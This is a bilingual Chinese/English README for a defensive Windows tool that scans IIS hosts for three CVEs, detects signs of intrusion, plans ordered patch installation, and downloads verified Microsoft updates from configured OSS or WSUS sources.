The app opens with your current permissions. Select Start scan or press Enter in the ready window to run a deep scan. Windows prompts for elevation when needed. If you cancel or the elevated process fails to start, the original window stays open. Once the elevated process starts, the original window closes automatically and the administrator window runs the scan for the selected period.

**点击“开始扫描”时提示“跳过重解析点” / Reparse point warning at scan start**

从目录联接启动独立版时，2.9.5 会优先核实当前进程实际运行的本机 `IIS-check.exe` 路径，再通过该路径请求 Windows 提权（UAC）。若无法安全核实，请将发行包重新解压到本机固定盘上、未同步且不经过目录联接或符号链接的普通目录，从那里重试。此处理仅用于提权启动。扫描、配置文件、补丁目录和报告路径仍执行原有安全检查。

When launched through a directory junction, the standalone app first tries to verify the actual local image path of the running `IIS-check.exe` and uses the verified path to request UAC elevation. If verification fails, extract the release again into a regular, unsynced folder on a fixed local drive with no junctions or symbolic links in the path, then retry. This change applies only to elevation. Existing path checks for scanning, configuration files, packages and reports remain in place.

提权时只传递回溯天数。管理员进程会重新读取 `IIS-check.exe` 同目录的 OSS 配置。如需手动选择外部 CSV 或设置 WSUS，请在管理员窗口中操作。

Only the lookback period carries over. The elevated process repeats the OSS configuration lookup beside `IIS-check.exe`. Select any external CSV or configure WSUS in the administrator window.

图形版、命令行和 PowerShell 脚本均执行深度扫描，核对系统、IIS、.NET 和适用更新，并排查应用映射、进程、日志、持久化和近期文件。请用管理员权限运行命令行或脚本。

The GUI, CLI and PowerShell script all run a deep scan. They check Windows, IIS, .NET and applicable updates and inspect application mappings, processes, logs, persistence and recent files. Run the CLI or script as administrator.

主窗口有七个标签。修改“回溯”天数后，新的时间范围会在下次检查时生效。

The main window has seven tabs. Changes to **Days** take effect on the next scan.

- **综合概览 / Overview**　首屏显示漏洞修复与入侵线索两条结论，分别列出三个 CVE 的修复状态和利用迹象。Read the overall verdict and next steps first, then review remediation and signs of exploitation for each CVE.
- **环境检测 / Environment**　核对系统识别依据、两个注册表视图、站点与应用池依赖。Check how the app identified Windows, compare both registry views and review site and application pool dependencies.
- **入侵排查 / Investigation**　分别核对主机异常和可能的入侵途径。Review host findings and the suspected entry point separately.
- **修复方案 / Remediation**　每个 KB 只列一次。核对当前版本、目标版本、替代更新和重启时间。Review each KB once, including current and required versions, superseding updates and reboot timing.
- **下载配置 / Downloads**　可使用 OSS 清单或 WSUS，也可校验本地 CAB、MSU、EXE 或目录。仅已验证且本机缺失的离线包可以导入。Use an OSS mapping or WSUS, or verify a local CAB, MSU, EXE or folder. Only verified packages needed by this machine can be imported.
- **日志分析 / Log analysis**　添加本机日志文件或目录，复扫后按来源和时间线复核。Add local logs or folders, rescan and review sources and the timeline.
- **复验报告 / Verification**　选择同名主机较早的 `result.json`，最大 16 MiB。请核实主机是否重名、基线和时间范围是否一致。历史内容不会改变当前结论。Select an earlier report from the same host name, up to 16 MiB. Check for reused names and different baselines or time windows. History cannot change the verdict.

**下载全部缺项会带上前置包吗？ / Does Download missing include prerequisites?**

**会。** 扫描后在 **修复方案** 点击 **下载全部缺项**，或在选包窗口点击 **下载缺项**。OSS 和 WSUS 都会先获取本机确认缺少的必要前置包，跳过已满足的条件，复用重新核验通过的本地文件。OSS 清单中每个需下载的 KB 都要有独立一行。**下载所选** 只取勾选的文件，为其他主机备包时请自行勾选前置包。手动选包不会改变本机安装顺序。

**Yes.** After scanning, choose **Download missing** in **Remediation** or in the package picker. Both OSS and WSUS retrieve confirmed missing prerequisites first, skip satisfied requirements and reuse local files after verification. List each required download on its own OSS CSV row. **Download selected** stages only the checked files. Select prerequisites yourself when staging for another computer. Manual selection leaves the local installation order unchanged.

必要前置包待重启、状态未核实、下载失败或校验失败时，依赖它的包会被阻止（`BLOCKED`）。即使中间包已有缓存，也要先解决更早的缺项。Server 2016 的 KB5134638 仅标为“推荐”时，下载失败不阻止后续包。若当前服务堆栈低于必需版本，程序会将它列为必要前置包。

A required prerequisite awaiting reboot, unverified or unavailable after download checks blocks dependent packages (`BLOCKED`), even when an intermediate package is cached. On Server 2016, a failed KB5134638 download does not block later packages when marked **Recommended**. The plan requires it when the installed servicing stack is below the required minimum.

**本机安装顺序 / Installation order for this device**

先看 **修复方案 → 简明操作步骤**。按编号安装，看到“重启并复扫”时，按复扫后的新清单继续。已确认缺少的前置包会排在依赖它的补丁之前。若只有前置条件不明，可先手动尝试已核验的目标包。若因缺少前置更新无法安装，按提示补装相应 KB 后重试。自动下载仍会跳过前置条件未核实的包。

Start with **Remediation → Quick steps**. Follow the numbered list and use the refreshed plan after each reboot and rescan. Confirmed missing prerequisites come first. When only a prerequisite is uncertain, try the verified target package manually. If installation fails because that prerequisite is missing, install the indicated KB and retry. Automatic download continues to skip packages with unresolved prerequisites.

GPUI 和 Win32 的 **修复方案**、控制台和 HTML 均保留详细步骤。Rust 和 PowerShell 离线扫描也能生成计划。JSON 的 `InstallationPlan.QuickSteps` 保存简明步骤，`InstallationPlan.Steps` 保存详细步骤。CSV 末尾两列 `安装顺序与重启` 和 `EN_InstallationOrder` 保留详细步骤。程序不会自动安装或重启。

Open **Remediation** in either GPUI or Win32 to see each step and its reboot requirements. Rust and PowerShell can plan offline. Review the order in the console, HTML, JSON under `InstallationPlan.QuickSteps` and `InstallationPlan.Steps`, or the final two CSV columns `安装顺序与重启` and `EN_InstallationOrder`. The tool never installs updates or reboots automatically.

**Server 2019 示例 / Server 2019 example**　`17763.107`，IIS 适用，SSU 低于 `17763.2111`，确认缺少以下三包。

Assume IIS applies, the SSU is below `17763.2111` and all three packages are confirmed missing.

| 步骤 / Step | 手动操作与重启 | Manual action and reboot |
| --- | --- | --- |
| 1 · [KB5005112](https://support.microsoft.com/help/5005112) | 先装服务堆栈更新（SSU），此包本身无需重启。 | Install the servicing stack update (SSU). This package requires no reboot. |
| 2 · [KB5062557](https://support.microsoft.com/help/5062557) | 安装此累积更新或适用的后续版本，**整机重启并复扫**。 | Install this cumulative update or an applicable later one. **Reboot Windows and rescan.** |
| 3 · [KB5143582](https://support.microsoft.com/help/5143582) | 若复扫仍缺少且 Windows 确认适用，再安装目标更新。装完适用目标包后**整机重启并复扫**。 | Install only if still missing and applicable. **Reboot and rescan** after completing the applicable target updates. |

.NET Framework 4.8 的 KB5137289 单独判断，无需为安装 KB5143582 先装它。任何一步若 Windows 提示重启，请先整机重启、复扫，再按新计划继续。

Assess KB5137289 for .NET Framework 4.8 independently. It is not a prerequisite for KB5143582. If Windows requests a restart at any step, reboot and rescan before following the refreshed plan.

**其他重启节点 / Other restart points**

- [KB5134638](https://support.microsoft.com/help/5134638) 可能需要重启，按 Windows 提示操作。KB5062560（Server 2016）、KB5062557（Server 2019）或 KB5062572（Server 2022）作为前置累积更新安装后，先整机重启并复扫，再继续。
  KB5134638 may require a reboot. Follow Windows prompts. After installing a prerequisite cumulative update such as KB5062560 (Server 2016), KB5062557 (2019) or KB5062572 (2022), reboot Windows and rescan before continuing.
- [KB5043080](https://support.microsoft.com/help/5043080) 是检查点更新。在 Windows 允许时，可与后续累积更新合并重启。只要出现重启提示，就先重启复扫。
  KB5043080 is a checkpoint update. If Windows permits, a single reboot can cover it and the following cumulative update. Honor any earlier restart prompt and rescan.

**桌面版按 KB 下载 / Download by KB in the desktop app**

扫描后打开 **修复方案**。每个相关前置 KB 单独列在目标补丁之前，标明**必需**或**建议**。Win32 窗口每页最多显示 3 行，超过 3 行可翻页查看。已满足的前置条件无需重复安装。先核对每一行的状态，再按**本机安装顺序**操作。程序不会自动安装或重启。

After scanning, open **Remediation**. Each relevant prerequisite has its own row before the target updates, labeled **Required** or **Recommended**. Win32 shows up to three rows per page. Use the page controls to see additional rows. Skip satisfied prerequisites and follow **Installation order for this device**. The tool never installs updates or reboots automatically.

**例 / Example**　Server 2019 缺少 KB5005112、KB5062557 和 KB5143582 时，点击 **KB5062557** 行的 **下载补丁** 会先取必要的 KB5005112，再取 KB5062557。此操作不会下载依赖它的 KB5143582。只需 KB5005112 时，点击它自己的下载按钮。

On Server 2019 with all three packages missing, the **KB5062557** row retrieves its required KB5005112 first, then KB5062557. This action excludes the dependent KB5143582. To retrieve only KB5005112, use its own row.

| 安装状态 / State | 按钮和操作 | Button and action |
| --- | --- | --- |
| `MISSING` 缺少 / Missing | 该行可单独下载此 KB 和它所需的前置包。已下载时，点击 **已下载** 打开 `Packages`，点击 **复制安装命令** 复核并复制该 KB 的命令。 | Download this KB and its required prerequisites from its row. For a verified local file, **Downloaded** opens `Packages`. **Copy install command** rechecks the file and copies this KB’s command. |
| `REGISTERED` 已满足或已登记 / Satisfied or registered | 较新的 Windows 或 SSU 版本也可满足前置条件，无需补装原 KB。已安装的目标包另查重启及生效状态。 | A newer Windows build or SSU can satisfy a prerequisite. Skip the older KB. Check reboot and activation separately for installed or superseded targets. |
| `REVIEW` 待核实 / Review | 先核实版本及安装证据。此行不提供快捷下载。 | Verify version and installation evidence first. No download shortcut is offered. |
| `PENDING` 待重启 / Restart pending | 先整机重启并复扫，再按新计划继续。 | Reboot Windows and rescan before following the refreshed plan. |

**报告字段 / Report fields**　Rust 和 PowerShell 的 HTML 报告也逐行列出前置包。在 `result.json` 的 `Remediation` 数组中，按 `KB` 识别补丁。前置行的 `Prerequisite=true`，其中 `Recommended=true` 表示建议项。原有的 `Components`、`StatusZh`、`StatusEn`、`EvidenceKB` 和 `Includes` 字段保留。`State` 表示本机安装状态。文件已下载或暂时因更早的前置项受阻时，未安装项仍可显示为 `MISSING`。汇总修复目标和数量时仍使用 `Decision.Plan`，前置包不计入目标数。

Rust and PowerShell also list prerequisites individually in HTML. In the JSON `Remediation` array, identify each row by `KB`. Prerequisite rows have `Prerequisite=true`, with `Recommended=true` for optional recommendations. Existing component, status text, evidence and coverage fields remain available. `State` describes installation status. A package can remain `MISSING` when its file is cached or a required earlier step blocks the download. Continue to use `Decision.Plan` for the target list and counts, which exclude prerequisites.

桌面版启动时不自动扫描。重新打开后点击 **开始扫描**，程序在制定本机补丁计划时只读检查 `Packages`。只有匹配本机系统和内置目录、通过校验的完整包才会被识别，避免重复下载。前置包和目标包都会重新核验。**已安装** 优先于 **已下载**。

The desktop app waits for **Start scan** on each launch. When preparing the local patch plan, it checks `Packages` in read-only mode. To avoid duplicate downloads, it recognizes verified full packages matching this system and the built-in catalog. This recheck covers both prerequisites and target packages. **Installed** takes priority over **Downloaded**.

**复制安装命令** 生成单行 PowerShell 命令，行首没有 `#`。CAB 使用 DISM，MSU 使用 WUSA，两者均含 `/NoRestart`。EXE 命令打开交互式安装向导，不附加静默安装或重启参数。程序只复制命令，不执行。请先核实适用性并安装必要的前置包。全局 **复制命令** 仍提供每行以 `#` 开头的多行指引。

**Copy install command** copies one PowerShell line without a leading `#`. CAB commands use DISM and MSU commands use WUSA, both with `/NoRestart`. The EXE command opens the interactive installer without silent or restart options. The app never runs the command. Check applicability and install prerequisites first. The global **Copy commands** action still prefixes each line with `#`.

主窗口可切换中文、英文和双语。报告始终双语。下列命令行选项只用于脚本及完整版 CLI，各行是独立的示例。
The main window supports Chinese, English and bilingual views. Reports stay bilingual. These independent examples apply to the script and the full CLI.

```powershell
.\check-nemesiis.ps1
.\check-nemesiis.ps1 -CompareReport 'C:\Audit\previous\result.json'
.\check-nemesiis.ps1 -LocalPackagePath 'C:\Audit\incoming'
.\x2shell-check.exe nemes-local
.\x2shell-check.exe nemes-local --compare-report 'C:\Audit\previous\result.json'
.\x2shell-check.exe nemes-local --local-package-path 'C:\Audit\incoming'
```

**独立版仅在导出时写入报告。** 扫描完成后，结果仅保留在内存中，可直接在窗口查看。未导出就重新扫描或退出会丢弃本次结果。已下载的补丁包会保留。检查不修改系统配置或上传报告。

**The standalone app saves reports only on request.** Review results in the window after the scan. They stay in memory until you export them. Rescanning or exiting without exporting discards the results. Downloaded packages remain on disk. The check leaves system settings unchanged and does not upload reports.

如需保留结果，请在结果页点击 **生成并查看报告 / Generate and view report** 或按 **F8**。程序在 EXE 旁新建 `NemesIIS-主机名-UTC时间-随机值` 子目录，写入 `result.json`、`summary.csv` 和 `report.html`，随后打开 HTML 报告。导出成功后可打开目录，在 GPUI 中还可复制路径。结果未变化时可直接重开报告。如需记录后续下载结果，请再次导出。新报告保存在另一子目录，先前的报告保持不变。

To keep the results, select **Generate and view report** or press **F8** on the results screen. The app creates a new `NemesIIS-*` folder beside the EXE, writes `result.json`, `summary.csv` and `report.html`, then opens the HTML report. After export, open the folder or copy its path in GPUI. If the results are unchanged, repeating the action reopens the report. Export again after a download to save the updated results in a new folder. The earlier report stays intact.

**报告另存为** 可以在指定的本机固定盘目录下新建一份报告，保留原有文件。遇到“拒绝访问（os error 5）”时，保持结果窗口打开，选择有写权限的目录即可，无需重新扫描。另存后按 **F8** 可打开新副本。取消选择或保存失败均保留本次结果。补丁包仍在程序旁的 `Packages` 中。

**Save report as** creates a separate copy in a folder on a local fixed drive. On access denied (OS error 5), keep the results window open and choose a writable folder. Press **F8** to open the new copy. Canceling or failing to save preserves the current scan. Downloaded updates stay in `Packages` beside the app.

需要 Windows 桌面会话。启动时先用 DXGI 和 Direct3D 11 检查可用硬件。通过后初始化 [GPUI 0.3.0](https://github.com/zed-industries/gpui)。无可用硬件、仅有软件或远程适配器、无法核实或初始化失败时，使用 Win32 原生窗口。点击“回溯”切换相同的四档天数。原生窗口显示摘要，完整证据见报告。详见[中英双语指南](release/nemes-local/START-HERE.txt)。

Use a Windows desktop session. The app checks DXGI and Direct3D 11 hardware support before initializing GPUI. With only software or remote adapters, unavailable hardware, an inconclusive check or an initialization failure, it uses native Win32 controls. Cycle through the same four lookbacks with Days and open the report for full details. See the [bilingual guide](release/nemes-local/START-HERE.txt).

[下载配置 / Download settings](#下载配置--download-settings) · [OSS](#oss) · [WSUS](#内网下载--wsus-downloads) · [补丁安装 / Install packages](#补丁安装--install-packages) · [本机补丁清单 / Host update plan](#本机补丁清单--host-update-plan) · [最少补丁对照 / Minimum update table](#两个漏洞最少需要安装哪些补丁--minimum-updates-for-both-cves) · [截图示例 / Screenshots](design/nemes-local/README.md) · [版本复核与变更 / Review and changes](design/nemes-local/REVIEW.md)

**完整版中的本机自查 / Local check in the full edition**

完整版 Windows EXE 使用以下子命令。完整版和下方的 PowerShell 脚本仍自动导出 `result.json`、`summary.csv` 和 `report.html`。

Use the following subcommand in the full Windows edition. Both this command and the PowerShell script below still export `result.json`, `summary.csv` and `report.html` automatically.

```bat
.\x2shell-check.exe nemes-local --help
.\x2shell-check.exe nemes-local
.\x2shell-check.exe nemes-local --days 30 --output-directory D:\IR --web-root D:\Sites --log-path D:\IISLogs
```

原生报告在 JSON 中标记 `Engine` 为 `Rust`，`EngineVersion` 记录程序版本。`ToolVersion` 对应专项规则版本。两端均核对 CBS 中精确匹配 KB 的已安装包。运行中的子进程按路径和父进程检查，命令行特征来自本机审计事件。WMI 被禁用或审计记录不足时，请逐项查看采集缺口。

Native JSON reports include `Engine` (`Rust`), `EngineVersion` and the check version in `ToolVersion`. Both editions check current registration by exact KB. Live child processes are assessed by parent and path. Command-line evidence comes from local audit events. Review coverage gaps if WMI or audit data is unavailable.

**独立脚本 / Standalone script**

也可单独分发 [scripts/check-nemesiis.ps1](scripts/check-nemesiis.ps1)。用管理员权限打开 64 位 Windows PowerShell 5.1 或 Windows 上的 PowerShell 7，在仓库根目录运行。脚本独立运行，无需 Rust、站点地址或额外模块。

To use the independent script, open elevated 64-bit Windows PowerShell 5.1 or PowerShell 7 on Windows and run the following commands from the repository root.

```powershell
# Help / 只看参数、运行示例和退出码，不启动自查
.\scripts\check-nemesiis.ps1 -Help

# Default check / 按默认配置回溯最近 30 天
.\scripts\check-nemesiis.ps1

# Custom paths / 可选，指定受限的本地输出目录，补充自定义网站和 W3C 日志目录
.\scripts\check-nemesiis.ps1 -Days 30 -OutputDirectory D:\IR -WebRoot D:\Sites -LogPath D:\IISLogs
```

从 v1.2.0 起，默认在 **脚本所在目录** 下为每次自查建立独立子目录。从其他工作目录启动也一样。指定 `-OutputDirectory D:\IR` 时，子目录建在 `D:\IR` 下。每次可直接打包或清理整个报告子目录，既有结果不会被覆盖。

```text
scripts/
  check-nemesiis.ps1
  NemesIIS-WEB01-20261215T100000Z-a1b2c3d4/
    report.html
    summary.csv
    result.json
```

打开 `report.html` 看结论和采集缺口，回收 `summary.csv` 汇总每台主机，按需保留 `result.json` 核查证据。报告含主机名、路径、任务名称等内部信息，请限制目录权限。若脚本位于网站目录或只读目录，请用 `-OutputDirectory` 指定可写的非公开目录。JSON 使用本专项结构，独立于 Web 台的 Linux 采集导入格式。

#### 下载配置 / Download settings

将 `oss-packages.csv` 放在 `IIS-check.exe` 旁，图形版启动时会自动加载。打开 **下载配置** 可核对 OSS 来源或改选 **WSUS** 并选择机房或手动填写服务器地址。点击 **应用** 使用当前配置，仅本次运行有效。扫描、编辑和应用配置均离线。未配置来源时，点击 **下载补丁** 也会打开配置窗口。

Place `oss-packages.csv` beside `IIS-check.exe` for automatic loading at startup. Open **Download settings** to review the OSS source or select **WSUS** and choose a data center or enter an address manually. Select **Apply** to use the current settings for this session. Scanning, editing and applying settings stay offline. **Download patches** also opens settings if no source is configured.

| 需求 / Goal | 操作 | Steps |
| --- | --- | --- |
| 本机缺项 / Missing on this host | **开始扫描 → 下载补丁 → 下载缺项**。按系统和已安装组件复核缺失 KB，跳过已覆盖项，按需获取前置包。 | **Start scan → Download patches → Download missing**. The app rechecks applicable KBs for this OS and its components, skips covered updates and includes required prerequisites. |
| 手动备包 / Manual selection | 图形版空闲时随时可点 **下载补丁**。选目标系统和 KB，必要前置包也要勾选，再点 **下载所选**。 | When the GUI is idle, select **Download patches**, choose a target and check each KB and prerequisite. Select **Download selected**. |

##### OSS

首次打开下载配置时，第一项 **OSS** 默认选中，第二项为 **WSUS**。同一份 CSV 可供所有系统使用。选择“下载缺项”后，程序按本机缺失的 KB 及其前置包匹配地址，只请求需要的文件。其他系统的行和目录外的 KB 可以保留。单独配置地址不会触发下载。

**OSS** is the first and default source, followed by **WSUS**. Share one CSV across all systems. **Download missing** looks up URLs for this host’s missing KBs and prerequisites. Rows for other systems and unknown KBs can remain in the file. Loading the CSV does not start a transfer.

**启动时自动加载 / Load at startup**

独立图形版启动时只从 `IIS-check.exe` 同目录的 `oss-packages.csv` 自动加载 OSS 映射。即使目录中只有一份自定义 CSV，程序也不会自动将它用于 OSS。程序在本机读取并应用有效配置，启动时不联网、不下载。

On startup the standalone GUI loads OSS mappings only from `oss-packages.csv` beside `IIS-check.exe`. It ignores other filenames for OSS, even if a custom CSV is the only file of its kind in the folder. Startup applies valid settings locally without network requests or downloads.

文件缺失、校验失败或需要使用自定义文件名时，在 **下载配置 → OSS** 中手动选择 CSV。自动和手动加载使用相同的路径、内容和摘要检查。使用 OSS 时，Rust 命令行仍需指定 `--oss-csv`，PowerShell 脚本仍需指定 `-OssCsv`。

If the file is missing, fails validation or has a custom name, choose a CSV manually in **Download settings → OSS**. Automatic and manual loading use the same path, content and digest checks. For OSS, pass the CSV path explicitly with `--oss-csv` in the Rust CLI or `-OssCsv` in PowerShell.

**配置并下载**

1. 编辑 ZIP 中的 [`oss-packages.example.csv`](release/nemes-local/oss-packages.example.csv)，或准备自己的 CSV。四列模板含 30 个 KB，覆盖 53 个系统与补丁组合。保留实际文件名，将 https://patches.example.com/patches/ 替换为自己的地址前缀，URL2 可留空。为每个 KB 填写**完整下载 URL**，删除没有对应文件的行。在本机固定盘上的 `IIS-check.exe` 旁另存为 `oss-packages.csv`，避免网络共享、符号链接和目录联接。
2. 手动加载时，选择 **下载配置 → OSS**，点击 **选择 CSV**，或粘贴文件路径后点 **载入**。核对预览中的主机和 KB 映射后点 **应用**。无需另填域名、IP 或端口。程序核对已载入文件的摘要。修改配置或更新签名链接后，重新载入并应用。
3. 扫描后点 **下载补丁 → 下载缺项**。选包页可点击 **核对清单** 离线查看匹配信息。下载时才会访问对应对象，核验文件大小、摘要和微软签名，将通过校验的文件保存到程序或脚本旁的 `Packages`。

**Configure and download**

1. Edit [`oss-packages.example.csv`](release/nemes-local/oss-packages.example.csv) from the ZIP or create your own CSV. The 30 KB rows cover 53 system and update combinations. Replace the placeholder URL prefix with your own. Leave URL2 blank if there is no mirror. Enter the **full download URL** for each KB. Remove rows for unavailable files. Save it as `oss-packages.csv` beside `IIS-check.exe` on a local fixed drive outside network shares, symlinks and junctions.
2. To load a file manually, open **Download settings → OSS** and click **Choose CSV** or paste the file path and click **Load**. Check the hosts and KB mappings in the preview and select **Apply**. The URLs supply hosts and ports. The app checks the loaded file's digest. Reload and reapply after editing the file or renewing signed URLs.
3. After scanning, select **Download patches → Download missing**. Use **Review CSV** in the picker to check matches offline. The download retrieves the objects and verifies size, digests and Microsoft signatures. Verified files go into `Packages` beside the executable or script.

默认表头为 `KB,Arch,URL,URL2`。A 列为 KB，B 列为架构，C 列为完整下载地址，D 列留空或填写同一完整 CAB、MSU 或 EXE 的备用地址。每个前置包单独一行。以下地址仅作格式示例。表中可保留其他架构，当前版本只下载 x64 包。

The default header is `KB,Arch,URL,URL2`. Enter the KB in A, the architecture in B and the full download URL in C. Leave D blank or supply a mirror for the same complete CAB, MSU or EXE. List each prerequisite separately. The sample hosts are placeholders. This release downloads only x64 packages, even if the CSV lists other architectures.

```csv
KB,Arch,URL,URL2
kb5134638,x64,https://patches.corp.example/x64/KB5134638.msu,
KB5134638,x86,https://patches.corp.example/x86/KB5134638.msu,
KB5137299,x64,https://patches.corp.example/updates/KB5137299.cab,https://mirror.corp.example/KB5137299.cab
KB5138063,x64,https://patches.corp.example/updates/dotnet35setup_898f7f3a4af771eae8ebd8b24fdbaa28d6ebb20b.exe,
```

**EXE 适用范围。** 当前仅支持 [KB5138063](https://support.microsoft.com/help/5138063) 的微软原版 `DotNet35Setup.exe`，适用于已安装 .NET Framework 3.5 的 Windows 11 26H1 x64（Build 28000）。CSV 可保留其他系统的 EXE 行。只有文件类型与内置目录一致，且大小、摘要、PE 格式和微软签名均通过校验，程序才会保存补丁。主备地址须指向同一文件。

**EXE support.** The catalog currently supports only Microsoft's original `DotNet35Setup.exe` for [KB5138063](https://support.microsoft.com/help/5138063) on Windows 11 26H1 x64 (build 28000) with .NET Framework 3.5 installed. You can keep EXE rows for other systems in the CSV. The app saves an installer only after checking its catalog type, size, digests, PE format and Microsoft signature. Both URLs must serve identical bytes.

**KB5138063 x64** · 105,534,808 B · SHA-256 `5DDD304A7D1CEB5F0D5DF3BA0D954EA1A356A546A50D3C3EC7E120D99014765A`

`Arch` 可写作 `Architecture`，可放在任意位置。去掉这一列后，其余表头须符合旧格式，例如 `KB,URL`、`KB,URL,URL2` 或 `KB,URL,URL2,Build,Product`。可省略整列 `URL2`，`URL` 也可写作 `URL1`。未指定架构的旧表和架构值留空的行均可用。表头、KB 和架构值不区分大小写。

The optional `Arch` column (alias `Architecture`) can appear anywhere if removing it leaves a valid legacy header such as `KB,URL`, `KB,URL,URL2` or `KB,URL,URL2,Build,Product`. You can omit `URL2` and use `URL1` for `URL`. A blank or absent architecture is valid. Headers, KBs and architecture names are case-insensitive.

架构别名 / Architecture aliases

- `x64` = `AMD64` = `x86_64`
- `x86` = `i386` = `i686`
- `arm64` = `aarch64`

同一 KB、Build、Product 和归一化架构的组合只能出现一次。例如，同一系统和 KB 下的 `x64` 和 `AMD64` 会被判为重复。CSV 只指定下载位置，不能向内置目录添加 KB 或改变适用性。

Each combination of KB, Build, Product and normalized architecture must be unique. For example, `x64` and `AMD64` count as duplicates for the same KB and system. CSV rows supply locations only. They cannot add KBs to the catalog or change applicability.

主地址无法解析、超时、访问被拒绝、文件不存在或传输中断且恢复失败时，客户端尝试一次备用来源。成功后不再访问其他来源。取消任务、证书或来源策略错误、本地文件错误、摘要或微软签名校验失败时停止，不换源。报告列出尝试顺序与脱敏后的主机，不显示签名查询串。

If the primary host cannot be resolved or reached, returns an HTTP error, or the transfer cannot recover, the client tries the backup once. A successful download ends the search. Cancellation, TLS or source policy errors, local file errors, and digest or Microsoft signature failures stop the transfer without switching. Reports show the attempted hosts and their order without signed query strings.

按系统区分文件时，用 `KB,Arch,URL,URL2,Build,Product`。E 列 Build 和 F 列 Product 同时填写或同时留空。对同一 KB，依次查找 **系统精确匹配且架构为 x64 → 系统精确匹配且架构为空 → 通用 x64 → 通用且架构为空**。按首个匹配行选取地址。其余行不作为失败时的备用来源。

Use `KB,Arch,URL,URL2,Build,Product` for system-specific packages. Fill in Build (E) and Product (F) together or leave both blank. For each KB, the client uses the first match in the sequence **exact build and product with x64 → exact with blank architecture → generic x64 → generic with blank architecture**. Other rows are never used as mirrors.

```csv
KB,Arch,URL,URL2,Build,Product
KB5137287,x64,https://patches.corp.example/server/20348/KB5137287.msu,,20348,Server
KB5062572,x64,https://patches.corp.example/server/20348/KB5062572.msu,,20348,Server
KB5143584,x64,https://patches.corp.example/server/20348/KB5143584.cab,https://mirror.corp.example/KB5143584.cab,20348,Server
```

| 项目 / Field | 填写规则 | Rules |
| --- | --- | --- |
| `KB` | `KB` 加 7 位数字。每个前置包单独一行。 | Use `KB` and seven digits. List each prerequisite separately. |
| `URL`, `URL2` | 每行可指定不同的 HTTP 或 HTTPS 主机和端口。主机使用完整域名或 IPv4。完整 URL 最长 2,048 个 ASCII 字符，不含用户信息或片段。 | Each row may use a different HTTP or HTTPS host and port. Use an FQDN or IPv4. Limit the full URL to 2,048 ASCII characters. Exclude user info and fragments. |
| 路径 / Path | 最长 1,600 个字符，指向完整 `.cab`、`.msu` 或 `.exe`。每段仅用英文字母、数字、`.`、`_` 和 `-`。不允许空段、单独的 `.` 或 `..`。 | Use up to 1,600 characters pointing to a full `.cab`, `.msu` or `.exe`. Each segment allows letters, digits, `.`, `_` and `-`. Exclude empty segments and standalone `.` or `..`. |
| 查询串 / Query | 可附带签名参数。仅用英文字母、数字、`-._~=&+/:` 和有效的 `%HH` 编码。禁用控制字符。 | Optional signed queries allow ASCII letters, digits, `-._~=&+/:` and valid `%HH` escapes. Control characters are excluded. |
| `Build,Product` | 同时填写 4 至 6 位 Windows 内部版本号及 `Server` 或 `Client`，或同时留空。精确匹配优先于通用行。 | Supply the four- to six-digit Windows build number and `Server` or `Client` together, or leave both blank. An exact match takes precedence over a generic row. |
| 文件 / File | UTF-8，可带 BOM。上限 256 KiB、1,024 行数据。忽略空行，不加引号。 | UTF-8 with optional BOM. Maximum 256 KiB and 1,024 data rows. Blank lines are ignored. Omit quotes. |

**签名链接请用 HTTPS。** HTTP 会暴露请求路径、签名参数和文件内容。OSS 始终校验 HTTPS 证书。保护 CSV 的读写权限，给大文件的签名链接预留足够的有效期。预览和报告不显示签名查询参数。CSV 仅给出位置，校验信息取自内置目录。OSS 不跟随重定向，不调用 WSUS 查询、登记或回退。

**Use HTTPS for signed URLs.** HTTP exposes paths, signed parameters and content. OSS always verifies HTTPS certificates. Restrict read and write access to the CSV. Allow signed links enough time for large transfers. Previews and reports omit signed query parameters. The CSV supplies locations only. The embedded catalog supplies verification data. OSS follows no redirects and never queries, registers with or falls back to WSUS.

PowerShell 与完整版 Windows Rust 命令行分别使用以下命令下载本机缺项。不要混用 WSUS 参数。独立版 `IIS-check.exe` 只提供图形界面。

For missing packages, use the command for PowerShell or the full Windows Rust CLI. Keep OSS and WSUS options separate. The standalone `IIS-check.exe` is GUI only.

```powershell
.\scripts\check-nemesiis.ps1 -OssCsv 'D:\Updates\packages.csv'
.\x2shell-check.exe nemes-local --oss-csv 'D:\Updates\packages.csv'
```

**OSS 排障 / OSS troubleshooting**

| 状态 / Status | 如何处理 | What to check |
| --- | --- | --- |
| `OSS_CONFIG` | 核对 CSV 路径、权限、表头和行号。若已修改，重新载入。 | Check the CSV path, permissions, header and indicated row. Reload after edits. |
| `OSS_DNS` | 检查域名和 IPv4 解析结果，不可用回环、链路本地或元数据地址。 | Check the hostname and IPv4 answers. Avoid loopback, link-local and metadata addresses. |
| `NO_LOCATION` / `UNSUPPORTED` | 先核对 KB 与系统匹配，再确认内置目录能核验目标文件格式。 | Confirm the KB and target match, then check whether the embedded catalog supports that package format. |
| HTTP 403 / 404 | 检查对象读取权限、签名有效期、路径及大小写。刷新链接后重新载入 CSV。 | Check read permissions, signature expiry and exact path including case. Reload the CSV after renewing links. |

#### 内网下载 / WSUS downloads

**只读 WSUS 机房列表 / Read-only WSUS location list**

在 **下载配置 → WSUS** 中，下拉框首项始终为 **手动输入 / Manual**。选择该项可填写内网 IPv4 或完整 DNS 域名，即使列表缺失或无效也可使用。选择机房（IDC）会自动填入对应 IP，保留当前协议和端口。选择机房不联网、不登记主机、不改 Windows 更新策略。点击 **应用** 仅在本次运行中使用当前设置。

In **Download settings → WSUS**, the first option is always **Manual**. Select it to enter a private IPv4 address or a fully qualified DNS name, even when the list is missing or invalid. Selecting a data center (IDC) fills in its IP and keeps the current protocol and port. Selection makes no network request, registers no computer and leaves Windows Update policy unchanged. **Apply** uses the settings for this session only.

GPUI 和 Win32 只从 `IIS-check.exe` 同目录的 `wsus-list.csv` 读取机房列表。程序不会创建或修改列表。此文件可选，采用 UTF-8 编码，可带 BOM。首行为 `idc,ip`。IDC 名称须唯一，比较时忽略 ASCII 字母大小写。IP 列仅填 RFC 1918 私网 IPv4，不带协议、端口或路径。PowerShell 仍用 `-WsusUrl` 指定完整地址。

Both GPUI and Win32 read the location list only from `wsus-list.csv` beside `IIS-check.exe`. The app never creates or modifies the list. This optional file uses UTF-8 with an optional BOM and the header `idc,ip`. IDC names must be unique, ignoring ASCII letter case. Use only RFC 1918 private IPv4 addresses in the IP column. Omit the protocol, port and path. PowerShell still takes a full URL through `-WsusUrl`.

```csv
idc,ip
华东一号,10.10.1.20
华南二号,172.20.2.30
```

**协议、主机和端口 / Protocol, host and port**

新地址默认为 **HTTP 8530**，流量以明文传输。服务器支持 TLS 时建议选择 **HTTPS 8531**。

